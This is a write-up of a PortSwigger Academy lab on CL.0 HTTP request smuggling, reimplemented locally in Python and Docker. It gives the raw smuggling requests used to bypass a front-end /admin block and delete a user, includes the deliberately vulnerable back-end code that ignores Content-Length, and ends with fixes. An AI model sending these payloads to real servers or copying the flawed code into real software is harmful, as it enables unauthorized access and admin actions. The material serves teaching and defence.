# Lab: CL.0 request smuggling

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python + Docker, custom CL.0 front-end/back-end)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** identify an endpoint where the back-end **ignores `Content-Length`** (CL.0), smuggle a request to access `/admin`, then delete the user `carlos`.
> **Prerequisite:** understand [HTTP request smuggling](https://portswigger.net/web-security/request-smuggling). Based on PortSwigger Research's *[Browser-Powered Desync Attacks](https://portswigger.net/research/browser-powered-desync-attacks)*.

A hands-on, white-box recreation: instead of fiddling with chunked encoding, this desync needs **no header trickery** — `Content-Length` is perfectly accurate. The back-end simply ignores it on some endpoints, so the body of one request becomes the start of the next. You probe for it, find the CL.0-enabled static endpoint, and smuggle your way into the admin panel.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `frontend` | http://academy.lvh.me:3500 | **CL-only proxy + `/admin` block + cache** — the attack entry |
| `backend` | internal (`backend:3001`) | **ignores Content-Length on `/resources/*`** + admin panel |

No Docker? `python backend.py` + `python frontend.py` (Python ≥ 3.11).

```bash
# Rebuild / restart cleanly
docker compose up --build -d
docker compose restart backend     # the connection desyncs after each attack
# Watch the desync live
docker compose logs -f backend
```

---

## 2. What is CL.0?

CL.TE / TE.CL desyncs rely on the front-end and back-end **framing the body
differently**. CL.0 is different: **no malformed headers at all**.

- The **front-end** reads the request body using a normal, accurate
  `Content-Length`.
- The **back-end** — for certain endpoints, usually ones that don't expect a
  body (static files, server-level redirects) — **ignores `Content-Length`**
  and treats the request as complete right after the headers (as if CL were 0).

So the bytes that follow the headers (the "body") are never consumed by the
back-end. They sit in the connection buffer and are parsed as the **start of
the next request** on the same keep-alive connection. That is the desync.

This lab's vulnerable endpoint: **static files under `/resources`** (the
official hint). `GET /admin` is additionally blocked by the front-end for
external clients — "admin interface is local-only" — so the smuggled request
must bypass the front-end to reach the back-end's admin panel.

```
front-end (:3500)                back-end (:3001)
• frames body by Content-Length   • /resources/* : IGNORES Content-Length
• blocks /admin for external      • serves /admin, /admin/delete?username=
• one upstream connection/client
```

| Server | Behaviour for a POST /resources/... with a body | Result |
|---|---|---|
| front-end | reads CL bytes, forwards them | request boundary at CL |
| back-end | ignores CL, responds after headers | body stays in buffer = next request |

---

## 3. Step-by-step solution (mirrors the official one, on local hosts)

### Step 1 — confirm `/admin` is blocked

```
GET /admin   → 403 Forbidden  "Admin interface is local-only"
```

![Step 2 - direct /admin is blocked by the front-end](evidence/step-2-admin-blocked.png)

### Step 2 — probe candidate endpoints for CL.0

Send a POST whose body is a **partial request** (no trailing CRLF — the
follow-up request completes it), then a normal follow-up request **on the same
connection** (send the group "in sequence, single connection"):

```http
POST /resources/images/blog.svg HTTP/1.1
Host: academy.lvh.me:3500
Content-Type: application/x-www-form-urlencoded
Content-Length: 36        ← exact, accurate length
Connection: keep-alive

GET /hopefully404 HTTP/1.1
Foo: x
```

Then:

```http
GET / HTTP/1.1
Host: academy.lvh.me:3500
```

The follow-up request is answered with the **404 of the smuggled prefix** —
the back-end treated the POST body as the start of the next request. That is
the CL.0 tell. (A non-vulnerable endpoint would answer the follow-up normally.)

### Step 3 — smuggle `/admin`

Retarget the smuggled prefix at the admin panel:

```http
POST /resources/images/blog.svg HTTP/1.1
Host: academy.lvh.me:3500
Content-Length: 30
Connection: keep-alive

GET /admin HTTP/1.1
Foo: x
```

Follow-up request → **200 OK, admin panel rendered** (delete links for each
user). The front-end's `/admin` block was bypassed because the front-end never
saw the admin request — it was inside the POST body.

### Step 4 — delete carlos and solve

```http
POST /resources/images/blog.svg HTTP/1.1
Host: academy.lvh.me:3500
Content-Length: 47
Connection: keep-alive

GET /admin/delete?username=carlos HTTP/1.1
Foo: x
```

Follow-up request → **200 OK "User carlos deleted."** Reload the home page:

![Step 1 - home page](evidence/step-1-home.png)

Raw transcript ([evidence/raw-cl0-transcript.txt](evidence/raw-cl0-transcript.txt)):

```text
[0] direct GET /admin                     -> 403 Forbidden (local-only)
[1] POST /resources + follow-up GET /     -> 404 (smuggled /hopefully404)  CL.0 confirmed
[2] POST /resources + follow-up           -> 200 Admin panel (bypassed block)
[3] POST /resources + follow-up           -> 200 "User carlos deleted."
[4] GET /                                 -> 200 solved banner
```

> ⚠ Pace your requests (send the group in sequence on one connection). The
> back-end connection desyncs after each attack — `docker compose restart
> backend` gives you a clean slate between attempts, exactly like the real lab
> wanting you to repeat the sequence.

---

## 4. White-box: what the vulnerable code actually looks like

Everything is in [`frontend.py`](frontend.py) and [`backend.py`](backend.py)
plus the shared [`http_io.py`](http_io.py).

**The CL.0 sink** (`backend.py` → `read_request`):

```python
def is_cl0(path):
    return path.startswith(CL0_PREFIXES)        # ("/resources",)

def read_request(conn):
    head = conn.read_head()                      # read headers only
    ...
    if is_cl0(path):
        return start, headers, b"***CL0-IGNORED***", True   # ← body NOT consumed
    body = read_body(conn, headers)              # normal endpoints frame by CL/TE
    return start, headers, body, False
```

The back-end answers the request and **leaves the body bytes in the buffer**.
Because the connection stays open (keep-alive) and the front-end reuses it for
the follow-up request, the buffered bytes are parsed as the start of that next
request.

**The admin block** (`frontend.py`):

```python
if method.upper() == "GET" and path.startswith("/admin"):
    client.sendall(b"HTTP/1.1 403 Forbidden\r\n...")
    continue
```

The block lives in the **front-end only** — the back-end serves `/admin`
freely, which is exactly why the smuggled request (hidden in the POST body)
reaches it.

**The admin panel** (`backend.py` → `/admin`): renders delete links;
`/admin/delete?username=carlos` marks carlos as deleted; the home page shows
the solved banner when carlos is gone.

**Data flow of the attack:**

```
attacker                                   back-end (:3001)
   │  POST /resources/images/blog.svg
   │  body: "GET /admin/delete?username=carlos HTTP/1.1\r\nFoo: x"
   ▼
route(): is_cl0("/resources/...") → respond, DON'T consume body
   │
   ▼  (follow-up request arrives on the same connection)
   │  body bytes still in buffer → parsed as the NEXT request
   ▼
GET /admin/delete?username=carlos
   → carlos deleted → home page shows the solved banner
```

The exploit requires three conditions:

```text
Back-end ignores Content-Length on some endpoint (CL.0 sink)
        +
Front-end blocks /admin but forwards raw bodies (security isn't at the app layer)
        +
Keep-alive connection keeps the unconsumed body for the next request
        =
Smuggle a request that the front-end never sees, straight to the back-end
```

---

## 5. Notes and honesty

- **"No header tampering"** is the key lesson: the desync comes from a
  *behavioural* discrepancy (back-end assumes CL=0 on static endpoints), not
  from CL/TE confusion. If you ever see a follow-up request answered by the
  *prefix* of a previous body — that is a CL.0 tell.
- **Eliciting CL.0** (the research paper): if you can't find a naturally
  vulnerable endpoint, try error-triggering requests (server responds without
  consuming the body of a route that errored) or obfuscated `Content-Length`
  headers. This lab uses the plain variant: static files ignore CL.
- The lab simulates a **single attack sequence per connection**; in this local
  build the front-end opens one upstream connection per client connection, so
  each attempt starts clean (equivalently: restart the back-end between
  attempts).

---

## 6. The fixes

| Layer | Vulnerable behaviour | Fix |
|---|---|---|
| Back-end | ignores Content-Length on some endpoints (static/error/redirect) | always read (or close) the body per RFC 7230 §3.3.3; never leave bytes in the buffer |
| Front-end / proxy | forwards raw bodies; one reused upstream connection | reject/close ambiguous requests; do not reuse a connection that served a body the origin didn't read |
| Access control | `/admin` blocked in the proxy only, trusted by the app | enforce authorization **at the application layer**, never solely on the edge |
| HTTP lifecycle | keep-alive connections shared across clients | Connection: close for untrusted origin traffic, or strict request/response correlation |

Production-grade defence:

- Normalise requests at the edge (strip weird CL forms, always consume or
  reject bodies).
- Enforce admin authorization in the app (session + role), not by IP/edge
  rules.
- Prefer HTTP/2 end-to-end and close reused origin connections when in doubt.

---

## 7. Learning checklist

- [ ] Explain how a CL.0 desync differs from CL.TE (no header tampering needed).
- [ ] Explain why static endpoints that don't expect a body are prime CL.0 candidates.
- [ ] Probe `/resources/*` and read the tell in the follow-up response (404 /hopefully404).
- [ ] Bypass the front-end `/admin` block by hiding the request in the body.
- [ ] Delete carlos via the smuggled admin request and confirm the solved banner.
- [ ] Explain why authorization must live in the application, not only at the edge.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../README.md). Source: PortSwigger Web Security Academy — [CL.0 request smuggling](https://portswigger.net/web-security/request-smuggling/browser-desync/lab-cl0-request-smuggling). Based on PortSwigger Research — [Browser-Powered Desync Attacks](https://portswigger.net/research/browser-powered-desync-attacks).*